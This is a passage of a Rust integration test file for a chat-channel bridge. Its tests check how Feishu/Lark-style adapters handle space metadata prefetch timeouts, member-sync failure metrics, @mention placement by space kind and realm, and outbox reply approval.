    assert_ne!(conn_bot, conn);
    let faulty_bot = Arc::new(FaultySpaceDriver::new(inner_bot.clone()));
    let bound_bot = v2_session::register_v2_driver(
        &h.channels,
        WS,
        &conn_bot,
        faulty_bot.clone(),
        Duration::from_secs(5),
    )
    .await
    .expect("register bot FaultySpaceDriver");

    let oc_bot_ok = "oc_04000000000000000000000000000007";
    let oc_bot_to = "oc_04000000000000000000000000000008";
    let oc_bot_mem = "oc_04000000000000000000000000000009";
    inner_bot.upsert_space(
        space_meta(oc_bot_ok, V2SpaceKind::Channel, "Bot单次预取成功群"),
        Vec::new(),
        false,
    );
    inner_bot.upsert_space(
        space_meta(oc_bot_to, V2SpaceKind::Group, "Bot超时不重取群"),
        Vec::new(),
        false,
    );
    inner_bot.upsert_space(
        space_meta(oc_bot_mem, V2SpaceKind::Group, "Bot成员复用群"),
        Vec::new(),
        true,
    );
    faulty_bot.set_fault(oc_bot_to, GetSpaceFault::Delay(Duration::from_secs(5)));

    let bot_ok_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound_bot,
        env_msg("ev_bot_ok", oc_bot_ok, "bot ok", 51),
        Duration::from_secs(1),
    )
    .await
    .expect("bot ok inbound");
    assert!(matches!(
        bot_ok_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert_eq!(faulty_bot.get_space_calls(oc_bot_ok), 1);

    let t_bot_to = std::time::Instant::now();
    let bot_to_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound_bot,
        env_msg("ev_bot_to", oc_bot_to, "bot timeout", 52),
        Duration::from_millis(80),
    )
    .await
    .expect("bot timeout inbound");
    assert!(matches!(
        bot_to_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert!(
        t_bot_to.elapsed() < Duration::from_millis(400),
        "bot describe_inbound re-waited on slow get_space: {:?}",
        t_bot_to.elapsed()
    );
    assert_eq!(faulty_bot.get_space_calls(oc_bot_to), 1);

    let mut bot_mem_caps = bound_bot.hello().capabilities;
    bot_mem_caps.audience = CapabilityState::available(AudienceSpec {
        can_list_spaces: false,
        can_list_members: true,
        reports_member_count: true,
        reports_external_boundary: false,
        receives_membership_events: false,
        cross_app_keys: Vec::new(),
    });
    bound_bot.update_capabilities(bot_mem_caps.clone());
    inner_bot.set_capabilities(bot_mem_caps);
    let bot_mem_out = inbound_v2::handle_envelope_with_timeout(
        &h.channels,
        WS,
        &bound_bot,
        env_msg("ev_bot_mem", oc_bot_mem, "bot mem sync reuse", 53),
        Duration::from_secs(1),
    )
    .await
    .expect("bot member reuse inbound");
    assert!(matches!(
        bot_mem_out,
        InboundV2Outcome::StoredMessage {
            duplicate: false,
            ..
        }
    ));
    assert_eq!(faulty_bot.get_space_calls(oc_bot_mem), 1);
    h.env
        .store()
        .read(|r| -> steve_channels::ChannelResult<()> {
            let sp = spaces::find_as(r, WS, &conn_bot, oc_bot_ok, Some("feishu"))?.unwrap();
            assert_eq!(sp.name, "Bot单次预取成功群");
            assert_eq!(sp.kind, "channel");
            let sp_mem = spaces::find_as(r, WS, &conn_bot, oc_bot_mem, Some("feishu"))?.unwrap();
            assert_eq!(sp_mem.name, "Bot成员复用群");
            let meta = steve_store::channel_spaces::v2::get_meta(r, &sp_mem.id)?.unwrap();
            assert!(meta.members_complete);
            Ok(())
        })
        .unwrap();

    // 7. SF3 direct `sync_space_members_v2`: `list_members` failure records strictly one failure.
    let mut mem_fail_caps = bound.hello().capabilities;
    mem_fail_caps.audience = CapabilityState::available(AudienceSpec {
        can_list_spaces: false,
        can_list_members: true,
        reports_member_count: false,
        reports_external_boundary: false,
        receives_membership_events: false,
        cross_app_keys: Vec::new(),
    });
    bound.update_capabilities(mem_fail_caps.clone());
    inner.set_capabilities(mem_fail_caps);
    faulty.set_fail_list_members(true);

    let before_direct_total = metric_sum(counts, "steve_channel_v2_member_sync_failures_total");
    let before_direct_err = metric_count(
        counts,
        "steve_channel_v2_member_sync_failures_total",
        &[("source", "member_sync"), ("reason", "list_members_error")],
    );
    let synced = h
        .channels
        .sync_space_members_v2(WS, &conn, oc_healthy)
        .await
        .expect("direct sync_space_members_v2");
    assert!(!synced);
    assert_eq!(
        metric_sum(counts, "steve_channel_v2_member_sync_failures_total") - before_direct_total,
        1
    );
    assert_eq!(
        metric_count(
            counts,
            "steve_channel_v2_member_sync_failures_total",
            &[("source", "member_sync"), ("reason", "list_members_error")],
        ) - before_direct_err,
        1
    );
}

#[derive(Debug, PartialEq, Eq)]
struct ExtractedMention {
    id: String,
    display_name: Option<String>,
    is_self: bool,
}

fn collect_inline_mentions(inlines: &[InlineNode], out: &mut Vec<ExtractedMention>) {
    for node in inlines {
        match node {
            InlineNode::Mention {
                target: MentionTarget::User { principal, is_self },
            } => out.push(ExtractedMention {
                id: principal.id.as_str().to_owned(),
                display_name: principal.display_name.clone(),
                is_self: *is_self,
            }),
            InlineNode::Styled { children, .. }
            | InlineNode::Link {
                label: children, ..
            } => {
                collect_inline_mentions(children, out);
            }
            _ => {}
        }
    }
}

fn extract_block_mentions(
    blocks: &[ContentBlock],
) -> (Vec<ExtractedMention>, Vec<ExtractedMention>) {
    let mut paragraph_mentions = Vec::new();
    let mut footer_mentions = Vec::new();
    for block in blocks {
        match block {
            ContentBlock::Paragraph { inlines } => {
                collect_inline_mentions(inlines, &mut paragraph_mentions);
            }
            ContentBlock::Footer { inlines } => {
                collect_inline_mentions(inlines, &mut footer_mentions);
            }
            _ => {}
        }
    }
    (paragraph_mentions, footer_mentions)
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_send_message_places_mentions_by_mode_and_space_kind() {
    let h = Harness::new();

    // Part A: DelegatedUser (`ext_ws`) over WebSocket.
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, fake.clone())
        .await
        .expect("start ws server");
    let conn = h
        .connect_ws(ext_ws::ADAPTER, &server.ws_url(), DEFAULT_TEST_WS_TOKEN)
        .await;
    eventually("ws delegated driver ready", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    let grp_loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("seed group peer"),
        None,
        None,
    );
    fake.inject_message(
        RemoteSpaceId::from(DEFAULT_DIRECT_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("seed dm"),
        None,
        None,
    );
    fake.inject_message(
        RemoteSpaceId::from(DEFAULT_SELF_SPACE),
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"),
        ActorOrigin::SelfManual,
        MessageContent::plain("seed self note"),
        None,
        None,
    );
    eventually("group, dm, and self_note spaces persisted", || async {
        h.env
            .store()
            .read(|r| {
                Ok::<_, steve_modules::ApiError>(
                    spaces::find_as(r, WS, &conn, DEFAULT_GROUP_SPACE, None)?.is_some()
                        && spaces::find_as(r, WS, &conn, DEFAULT_DIRECT_SPACE, None)?.is_some()
                        && spaces::find_as(r, WS, &conn, DEFAULT_SELF_SPACE, None)?.is_some(),
                )
            })
            .unwrap()
    })
    .await;

    let cx = h.conns.cx(WS, &conn).unwrap();
    let grp_reply = ActTarget::Reply {
        to: MessageRef::platform(
            DEFAULT_GROUP_SPACE,
            grp_loc.platform_id.as_ref().unwrap().as_str(),
        ),
        in_thread: false,
    };

    // 1) Duplicate peer handles collapse to one leading InlinePrefix mention and preserve reply_to.
    let mut peer_content = OutContent::text("[AI] 我来看一下");
    peer_content.at = vec![
        format!("fake-realm-1:id:{DEFAULT_PEER_ID}"),
        DEFAULT_PEER_ID.into(),
    ];
    ActAsUser::send(
        &*h.self_ext,
        &cx,
        &grp_reply,
        &peer_content,
        &SendKey("k_m_peer".into()),
    )
    .await
    .expect("send peer mention");
    let (req, _) = fake.sent_messages().pop().expect("peer sent");
    assert_eq!(
        req.target
            .reply_to
            .as_ref()
            .and_then(|l| l.platform_id.as_ref()),
        grp_loc.platform_id.as_ref()
    );
    let (para, footer) = extract_block_mentions(&req.content.blocks);
    assert_eq!(
        para,
        vec![ExtractedMention {
            id: DEFAULT_PEER_ID.into(),
            display_name: Some("Ada".into()),
            is_self: false,
        }]
    );
    assert!(footer.is_empty());
    assert!(matches!(
        req.content.blocks.first(),
        Some(ContentBlock::Paragraph { inlines })
            if matches!(inlines.first(), Some(InlineNode::Mention { .. }))
    ));

    // 2) DelegatedUser self handle is suppressed completely (neither inline prefix nor footer).
    let mut self_content = OutContent::text("[AI] 收到");
    self_content.at = vec![format!("fake-realm-1:id:{DEFAULT_OWNER_ID}")];
    ActAsUser::send(
        &*h.self_ext,
        &cx,
        &grp_reply,
        &self_content,
        &SendKey("k_m_self".into()),
    )
    .await
    .expect("send self mention");
    let (req, _) = fake.sent_messages().pop().expect("self sent");
    assert_eq!(
        req.target
            .reply_to
            .as_ref()
            .and_then(|l| l.platform_id.as_ref()),
        grp_loc.platform_id.as_ref()
    );
    let (para, footer) = extract_block_mentions(&req.content.blocks);
    assert!(
        para.is_empty() && footer.is_empty(),
        "DelegatedUser self mention must be suppressed everywhere: para={para:?} footer={footer:?}"
    );
    assert!(
        !req.content
            .blocks
            .iter()
            .any(|b| matches!(b, ContentBlock::Footer { .. })),
        "DelegatedUser self reply must not emit a footer: {:?}",
        req.content.blocks
    );
    assert!(req.content.plain_fallback.contains("[AI] 收到"));
    assert!(!req.content.plain_fallback.contains("发送给"));
    assert!(!req.content.plain_fallback.contains("由 Steve 代发"));

    // 3) Unresolved sender display name leaves `display_name: None`.
    let mut unresolved = OutContent::text("[AI] 检查中");
    unresolved.at = vec!["fake-realm-1:id:u_unknown_99".into()];
    ActAsUser::send(
        &*h.self_ext,
        &cx,
        &grp_reply,
        &unresolved,
        &SendKey("k_m_unknown".into()),
    )
    .await
    .expect("send unresolved mention");
    let (req, _) = fake.sent_messages().pop().expect("unresolved sent");
    let (para, footer) = extract_block_mentions(&req.content.blocks);
    assert_eq!(
        para,
        vec![ExtractedMention {
            id: "u_unknown_99".into(),
            display_name: None,
            is_self: false,
        }]
    );
    assert!(footer.is_empty());

    // 4) Direct and SelfNote spaces suppress mentions across all blocks.
    let mut dm_content = OutContent::text("[AI] 私聊回复");
    dm_content.at = vec![format!("fake-realm-1:id:{DEFAULT_PEER_ID}")];
    ActAsUser::send(
        &*h.self_ext,
        &cx,
        &ActTarget::Space {
            ext_id: DEFAULT_DIRECT_SPACE.into(),
        },
        &dm_content,
        &SendKey("k_m_dm".into()),
    )
    .await
    .expect("send dm");
    let (req, _) = fake.sent_messages().pop().expect("dm sent");
    let (para, footer) = extract_block_mentions(&req.content.blocks);
    assert!(
        para.is_empty() && footer.is_empty(),
        "dm must have no mentions"
    );

    let mut self_note_content = OutContent::text("[AI] 备忘");
    self_note_content.at = vec![format!("fake-realm-1:id:{DEFAULT_OWNER_ID}")];
    ActAsUser::send(
        &*h.self_ext,
        &cx,
        &ActTarget::Space {
            ext_id: DEFAULT_SELF_SPACE.into(),
        },
        &self_note_content,
        &SendKey("k_m_self_note".into()),
    )
    .await
    .expect("send self note");
    let (req, _) = fake.sent_messages().pop().expect("self note sent");
    let (para, footer) = extract_block_mentions(&req.content.blocks);
    assert!(
        para.is_empty() && footer.is_empty(),
        "self_note must have no mentions"
    );

    // Part B: FullBot (`ext_ws.bot`) places peer mention inline and suppresses bot self mention.
    let bot_fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
    let bot_server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, bot_fake.clone())
        .await
        .expect("start bot ws server");
    let bot_conn = h
        .connect_ws(
            ext_ws::BOT_ADAPTER,
            &bot_server.ws_url(),
            DEFAULT_TEST_WS_TOKEN,
        )
        .await;
    eventually("ws bot driver ready", || async {
        h.channels.drivers().get(&bot_conn).is_some() && bot_fake.subscriber_count() > 0
    })
    .await;
    let bot_grp_loc = bot_fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("bot group peer"),
        None,
        None,
    );
    eventually("bot group persisted", || async {
        h.env
            .store()
            .read(|r| {
                Ok::<_, steve_modules::ApiError>(
                    spaces::find_as(r, WS, &bot_conn, DEFAULT_GROUP_SPACE, None)?.is_some(),
                )
            })
            .unwrap()
    })
    .await;

    let bot_cx = h.conns.cx(WS, &bot_conn).unwrap();
    let bot_target = ActTarget::Reply {
        to: MessageRef::platform(
            DEFAULT_GROUP_SPACE,
            bot_grp_loc.platform_id.as_ref().unwrap().as_str(),
        ),
        in_thread: false,
    };

    let mut bot_peer = OutContent::text("收到请求");
    bot_peer.at = vec![format!("fake-realm-1:id:{DEFAULT_PEER_ID}")];
    h.bot_ext
        .send_message(
            &bot_cx,
            &bot_target,
            &bot_peer,
            &SendKey("k_bot_peer".into()),
        )
        .await
        .expect("bot send peer mention");
    let (req, _) = bot_fake.sent_messages().pop().expect("bot peer sent");
    let (para, footer) = extract_block_mentions(&req.content.blocks);
    assert_eq!(
        para,
        vec![ExtractedMention {
            id: DEFAULT_PEER_ID.into(),
            display_name: Some("Ada".into()),
            is_self: false,
        }]
    );
    assert!(footer.is_empty());

    let mut bot_self = OutContent::text("自检结果");
    bot_self.at = vec![format!("fake-realm-1:id:{DEFAULT_BOT_ID}")];
    h.bot_ext
        .send_message(
            &bot_cx,
            &bot_target,
            &bot_self,
            &SendKey("k_bot_self".into()),
        )
        .await
        .expect("bot send self suppressed");
    let (req, _) = bot_fake.sent_messages().pop().expect("bot self sent");
    let (para, footer) = extract_block_mentions(&req.content.blocks);
    assert!(
        para.is_empty() && footer.is_empty(),
        "Bot self mention must be suppressed: para={para:?} footer={footer:?}"
    );
}

struct OfflineExtWsStub {
    identity: Mutex<(String, Value)>,
    sent_at: Mutex<Vec<(String, Vec<String>)>>,
}

impl OfflineExtWsStub {
    fn new(handle: &str, config: Value) -> Self {
        Self {
            identity: Mutex::new((handle.to_owned(), config)),
            sent_at: Mutex::new(Vec::new()),
        }
    }

    fn set_identity(&self, handle: &str, config: Value) {
        *self.identity.lock().unwrap() = (handle.to_owned(), config);
    }
}

#[async_trait]
impl ConnectionProvider for OfflineExtWsStub {
    fn id(&self) -> &str {
        ext_ws::ADAPTER
    }

    fn system(&self) -> &str {
        ext_ws::SYSTEM
    }

    fn name(&self) -> &str {
        "Offline ExtWs Stub"
    }

    fn caps(&self) -> &[&'static str] {
        &["msg.receive", "msg.send_as_user"]
    }

    fn auth(&self) -> AuthKind {
        AuthKind::None
    }

    async fn verify(&self, _: &ConnCx) -> Result<AccountInfo, ProviderError> {
        let (handle, config) = self.identity.lock().unwrap().clone();
        Ok(AccountInfo::new(handle, "Owner").config(config))
    }
}

#[async_trait]
impl ChannelAdapter for OfflineExtWsStub {
    fn features(&self) -> ChannelFeatures {
        ChannelFeatures {
            thread_reply: true,
            ..ChannelFeatures::default()
        }
    }

    async fn space_info(&self, _: &ConnCx, ext_id: &str) -> Result<SpaceInfo, AdapterError> {
        Ok(SpaceInfo {
            name: format!("Group {ext_id}"),
            kind: SpaceKind::Group,
            member_count: 3,
            bot_count: Some(0),
            has_external: false,
        })
    }

    async fn members(&self, _: &ConnCx, _: &str) -> Result<Vec<MemberInfo>, AdapterError> {
        Ok(Vec::new())
    }

    async fn send_message(
        &self,
        _: &ConnCx,
        _: &ActTarget,
        _: &OutContent,
        _: &SendKey,
    ) -> Result<Sent, AdapterError> {
        Ok(Sent::id("om_stub_bot"))
    }

    async fn recall(&self, _: &ConnCx, _: &str) -> Result<(), AdapterError> {
        Ok(())
    }
}

#[async_trait]
impl ActAsUser for OfflineExtWsStub {
    fn adapter_id(&self) -> &str {
        ext_ws::ADAPTER
    }

    async fn send(
        &self,
        cx: &ConnCx,
        _: &ActTarget,
        content: &OutContent,
        key: &SendKey,
    ) -> Result<Sent, AdapterError> {
        self.sent_at
            .lock()
            .unwrap()
            .push((cx.id().to_owned(), content.at.clone()));
        Ok(Sent::id(format!("om_stub_user_{}", key.0)))
    }
}

struct OutboxTestEnv {
    env: TestEnv,
    _keys: tempfile::TempDir,
    conns: Connections,
    channels: Channels,
    self_ext: Arc<ExtWs>,
    outbox: Arc<Outbox>,
    tx: Option<tokio::sync::mpsc::Sender<Notification>>,
}

impl OutboxTestEnv {
    fn with_stub(stub: Option<Arc<OfflineExtWsStub>>) -> Self {
        let core = Arc::new(FakeCore::default());
        let flow_setup = FlowSetup::new(core.clone());
        let disclosure = Disclosure::new();
        let link = OutLink::new();
        let reg_disclosure = disclosure.clone();
        let reg_link = link.clone();
        let env = TestEnv::new(|r| {
            flow_setup.register(r);
            connections::register(r);
            r.outbound_check(Box::new(reg_disclosure));
            r.decision(SUBJECT_MESSAGE, reg_link.handler());
        });
        disclosure.bind(env.store().clone(), env.gateway.clone());
        link.bind_clock(env.clock.clone());
        *core.store.lock().unwrap() = Some(env.store().clone());
        env.store().write(|w| ensure_seeds(w, WS)).unwrap();
        env.store()
            .write(|w| {
                steve_store::Systems(w).upsert_declared(
                    ext_ws::SYSTEM,
                    ext_ws::SYSTEM_LABEL,
                    "ext_ws",
                    steve_store::now(),
                )
            })
            .unwrap();

        let keys = tempfile::tempdir().unwrap();
        let vault = Vault::new(
            env.store().clone(),
            Arc::new(FileKeyStore::open(keys.path()).unwrap()),
        );
        vault.init(WS, ME).unwrap();

        let self_ext = Arc::new(ExtWs::with_timing(fast_timing()));
        let bot_ext = Arc::new(ExtWs::bot_with_timing(fast_timing()));
        let mut conns_builder = Connections::builder(
            env.modules.clone(),
            vault,
            ConnectionsConfig::new(Vec::new(), true, |_| None),
        );
        conns_builder = if let Some(s) = &stub {
            conns_builder.provider(s.clone())
        } else {
            conns_builder
                .provider(self_ext.clone())
                .provider(bot_ext.clone())
        };
        let conns = conns_builder.build();

        let outbox = Arc::new(Outbox::new(link).act_as_user(match &stub {
            Some(s) => s.clone() as Arc<dyn ActAsUser>,
            None => self_ext.clone() as Arc<dyn ActAsUser>,
        }));
        let replies = Arc::new(Replies::new().outbound(outbox.clone()));
        let flow = flow_setup
            .connections(conns.clone())
            .build(env.modules.clone(), Arc::new(LinearExecutor));

        let mut ch_builder =
            Channels::builder(env.modules.clone(), conns.clone(), Arc::new(flow.clone()))
                .decl(ext_ws::decl())
                .responder(replies)
                .flow(flow);
        ch_builder = if let Some(s) = &stub {
            ch_builder.adapter(s.clone())
        } else {
            ch_builder
                .decl(ext_ws::bot_decl())
                .adapter(bot_ext.clone())
                .media(self_ext.clone())
                .media(bot_ext.clone())
                .history(self_ext.clone())
                .history(bot_ext.clone())
                .profiles(self_ext.clone())
                .profiles(bot_ext.clone())
                .connector(self_ext.clone())
                .connector(bot_ext.clone())
        };
        let channels = ch_builder.build();

        let tx = if stub.is_none() {
            let rt = ConnectionRuntime::builder(channels.clone())
                .hook(
                    ext_ws::ADAPTER,
                    Some(ext_ws::decl()),
                    Arc::new(ExtWsHook::new(channels.clone(), self_ext.clone())),
                )
                .hook(
                    ext_ws::BOT_ADAPTER,
                    Some(ext_ws::bot_decl()),
                    Arc::new(ExtWsHook::new(channels.clone(), bot_ext.clone())),
                )
                .build();
            let (tx, rx) = tokio::sync::mpsc::channel(256);
            let _handle = rt.start(rx);
            Some(tx)
        } else {
            None
        };

        Self {
            env,
            _keys: keys,
            conns,
            channels,
            self_ext,
            outbox,
            tx,
        }
    }

    async fn flush_events(&self) {
        if let Some(tx) = &self.tx {
            for ev in self.env.take_events() {
                let _ = tx.send(steve_modules::testkit::notification(ev)).await;
            }
        } else {
            let _ = self.env.take_events();
        }
    }
}

async fn submit_and_approve_as_you(
    h: &OutboxTestEnv,
    source_message_id: String,
    key: &str,
    markdown: &str,
) {
    let who = caller(WS, ME);
    let d = h
        .outbox
        .submit(
            &h.channels,
            &who,
            DeliveryIntent {
                key: key.into(),
                identity: PipelineIdentity::AsYou,
                content: PipelineContent {
                    markdown: markdown.into(),
                    ..Default::default()
                },
                source_message_id: Some(source_message_id),
                space_id: None,
                party_id: None,
                reason: "reply".into(),
                urgency: "normal".into(),
            },
        )
        .await
        .expect("submit outbox");
    assert_eq!(d.status, "draft");
    let checking = || {
        inspect::messages::message_count_by_draft(h.env.store()).unwrap()[0]
            .as_i64()
            .unwrap()
    };
    eventually("draft disclosure checks finish", || async {
        if checking() == 0 {
            return true;
        }
        h.outbox.send_due(&h.channels).await;
        checking() == 0
    })
    .await;
    let did = d.decision_id.as_deref().expect("draft decision_id");
    steve_modules::decisions::dispatch(&h.env.modules, &who, did, "yes", "")
        .expect("approve reply")
        .expect("decision");
    h.env.clock.advance(11_000);
    let sent_count = h.outbox.send_due(&h.channels).await;
    if sent_count != 1 {
        let status = inspect::messages::message_status(h.env.store(), &d.message_id).unwrap();
        let dec = h
            .env
            .store()
            .read(|r| steve_store::decision_repo::get(r, did))
            .unwrap();
        let state = h
            .env
            .store()
            .read(|r| steve_channels::send_state::get(r, &d.message_id))
            .unwrap();
        panic!(
            "send_due returned {sent_count} for key={key} msg={} now={} status={status:?} dec={dec:?} send_state={state:?}",
            d.message_id,
            h.channels.now(),
        );
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_outbox_scopes_mentions_to_realm_id_prefix_and_fails_closed_without_realm() {
    let stub = Arc::new(OfflineExtWsStub::new(
        "lark-t1:id:owner_1",
        json!({ ext_ws::REALM: "lark-t1" }),
    ));
    let h = OutboxTestEnv::with_stub(Some(stub.clone()));
    h.env
        .gateway
        .script(CHECK_HEAD, r#"{"verdict": "pass", "spans": []}"#);

    let conn_with_realm = h
        .conns
        .connect(
            &caller(WS, ME),
            ext_ws::ADAPTER,
            Vec::new(),
            json!({}),
            Vec::new(),
            None,
            None,
        )
        .await
        .expect("create offline ext_ws conn")
        .connection_id;

    // 1) Mixed handles (`ou_foreign`, `lark-t1:stable:on_1`, `lark-t1:id:7002`) pick `lark-t1:id:7002`.
    let mut m_match = InboundMessage::text(
        "oc_grp_1",
        "om_scope_match",
        HandleRef::new(ext_ws::SYSTEM, "ou_foreign")
            .with_extra("lark-t1:stable:on_1")
            .with_extra("lark-t1:id:7002"),
        "hello",
        h.channels.now(),
    );
    m_match.space_kind = Some(SpaceKind::Group);
    let in_match = h
        .channels
        .on_message(WS, &conn_with_realm, m_match)
        .await
        .expect("ingest match msg");
    submit_and_approve_as_you(&h, in_match.message_id, "k_scope_1", "好的收到").await;
    {
        let sent = stub.sent_at.lock().unwrap();
        assert_eq!(sent.len(), 1);
        assert_eq!(
            sent.last(),
            Some(&(conn_with_realm.clone(), vec!["lark-t1:id:7002".to_string()]))
        );
    }

    // 2) Only foreign and `:stable:` handles -> no `{realm}:id:` match -> empty `content.at`.
    let mut m_stable = InboundMessage::text(
        "oc_grp_1",
        "om_scope_stable",
        HandleRef::new(ext_ws::SYSTEM, "ou_foreign_only").with_extra("lark-t1:stable:on_only"),
        "hello again",
        h.channels.now(),
    );
    m_stable.space_kind = Some(SpaceKind::Group);
    let in_stable = h
        .channels
        .on_message(WS, &conn_with_realm, m_stable)
        .await
        .expect("ingest stable-only msg");
    submit_and_approve_as_you(&h, in_stable.message_id, "k_scope_2", "我再确认一下").await;
    {
        let sent = stub.sent_at.lock().unwrap();
        assert_eq!(sent.len(), 2);
        assert_eq!(sent.last(), Some(&(conn_with_realm.clone(), Vec::new())));
    }

    // 3) No live driver AND missing `realm` in connection config -> fails closed with empty `content.at`.
    stub.set_identity("lark-t1:id:owner_2", json!({}));
    let conn_no_realm = h
        .conns
        .connect(
            &caller(WS, ME),
            ext_ws::ADAPTER,
            Vec::new(),
            json!({}),
            Vec::new(),
            None,
            None,
        )
        .await
        .expect("create offline ext_ws conn without realm")
        .connection_id;
    let mut m_no_realm = InboundMessage::text(
        "oc_grp_2",
        "om_no_realm",
        HandleRef::new(ext_ws::SYSTEM, "lark-t1:id:7003"),
        "ping",
        h.channels.now(),
    );
    m_no_realm.space_kind = Some(SpaceKind::Group);
    let in_no_realm = h
        .channels
        .on_message(WS, &conn_no_realm, m_no_realm)
        .await
        .expect("ingest no-realm msg");
    submit_and_approve_as_you(&h, in_no_realm.message_id, "k_scope_3", "稍后回复").await;
    {
        let sent = stub.sent_at.lock().unwrap();
        assert_eq!(sent.len(), 3);
        assert_eq!(sent.last(), Some(&(conn_no_realm, Vec::new())));
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_e2e_command_reply_mentions_peer_inline_and_omits_owner_self() {
    let h = OutboxTestEnv::with_stub(None);
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, fake.clone())
        .await
        .expect("start ws server");

    let mut fields = BTreeMap::new();
    fields.insert(ext_ws::URL.to_string(), Zeroizing::new(server.ws_url()));
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    let conn = h
        .conns
        .create(&caller(WS, ME), ext_ws::ADAPTER, &fields, json!({}))
        .await
        .expect("create ws connection")
        .id;
    h.flush_events().await;
    eventually("e2e ws driver registered and subscribed", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    h.env
        .gateway
        .script(CHECK_HEAD, r#"{"verdict":"pass","spans":[]}"#);
    h.env
        .gateway
        .script("你是一道隐私关卡", r#"{"verdict":"safe","why":"公开询问"}"#);
    h.env.gateway.script(
        H_SAFETY,
        r#"{"text":"查到了相关文档。","needs_approval":false,"why":"按指令"}"#,
    );
    seed::connections::set_channel_trigger(
        h.env.store(),
        &json!({"on":true,"words":["/a"],"where":["*"],"who":["*"],"reply":"thread","mark":true})
            .to_string(),
        &conn,
    )
    .expect("set /a trigger");

    // 1) Owner sends `/a` in group -> reply quotes owner message and omits @Owner everywhere.
    let owner_loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"),
        ActorOrigin::SelfManual,
        MessageContent::plain("/a 查一下知识库"),
        None,
        None,
    );
    eventually("owner /a reply sent over channel.v2", || async {
        !fake.sent_messages().is_empty()
    })
    .await;
    let sent = fake.sent_messages();
    assert_eq!(sent.len(), 1);
    let owner_req = &sent[0].0;
    assert_eq!(
        owner_req
            .target
            .reply_to
            .as_ref()
            .and_then(|l| l.platform_id.as_ref()),
        owner_loc.platform_id.as_ref()
    );
    let (para, footer) = extract_block_mentions(&owner_req.content.blocks);
    assert!(
        para.is_empty() && footer.is_empty(),
        "owner /a reply must emit no self mention anywhere: para={para:?} footer={footer:?}"
    );
    assert!(
        !owner_req
            .content
            .blocks
            .iter()
            .any(|b| matches!(b, ContentBlock::Footer { .. })),
        "owner /a reply must not emit a footer: {:?}",
        owner_req.content.blocks
    );
    assert!(owner_req.content.plain_fallback.contains("[AI] "));
    assert!(!owner_req.content.plain_fallback.contains("发送给"));
    assert!(!owner_req.content.plain_fallback.contains("由 Steve 代发"));

    // 2) Peer sends `/a` in group -> reply quotes peer message and puts @Ada in InlinePrefix.
    h.env
        .gateway
        .script("你是一道隐私关卡", r#"{"verdict":"safe","why":"公开询问"}"#);
    h.env.gateway.script(
        H_SAFETY,
        r#"{"text":"这是群里的公开进展。","needs_approval":false,"why":"按指令"}"#,
    );
    let peer_loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("/a 也帮我查一下"),
        None,
        None,
    );
    eventually("peer /a reply sent over channel.v2", || async {
        fake.sent_messages().len() >= 2
    })
    .await;
    let sent = fake.sent_messages();
    assert_eq!(sent.len(), 2);
    let peer_req = &sent[1].0;
    assert_eq!(
        peer_req
            .target
            .reply_to
            .as_ref()
            .and_then(|l| l.platform_id.as_ref()),
        peer_loc.platform_id.as_ref()
    );
    let (para, footer) = extract_block_mentions(&peer_req.content.blocks);
    assert_eq!(
        para,
        vec![ExtractedMention {
            id: DEFAULT_PEER_ID.into(),
            display_name: Some("Ada".into()),
            is_self: false,
        }]
    );
    assert!(footer.is_empty());
    assert!(matches!(
        peer_req.content.blocks.first(),
        Some(ContentBlock::Paragraph { inlines })
            if matches!(inlines.first(), Some(InlineNode::Mention { .. }))
    ));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_hook_handshake_ready_does_not_overwrite_concurrent_reauth() {
    let _metric_guard = metric_test_lock().await;
    let counts = ensure_metric_recorder();
    let h = Harness::new();

    let inner = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    inner.set_plugin_id("calrace");
    inner.declare_extra_profile(ProfileDecl {
        id: "workspace_ops.v1".into(),
        spec_version: 1,
        capabilities: vec!["workspace.ops".into()],
    });
    inner.set_profile_handler(|req| match (req.profile.as_str(), req.method.as_str()) {
        ("workspace_ops.v1", "ops.manifest") => Ok(json!({
            "id": "calrace",
            "operations": [],
            "events": []
        })),
        _ => Err(ChannelError::invalid_field("method", "unknown")),
    });
    let driver = Arc::new(FaultySpaceDriver::new(inner));
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, driver.clone())
        .await
        .expect("start ws server");

    // Seed connection row (`status = "ok"`) without flushing events to `ConnectionRuntime` yet.
    let mut fields = BTreeMap::new();
    fields.insert(ext_ws::URL.to_string(), Zeroizing::new(server.ws_url()));
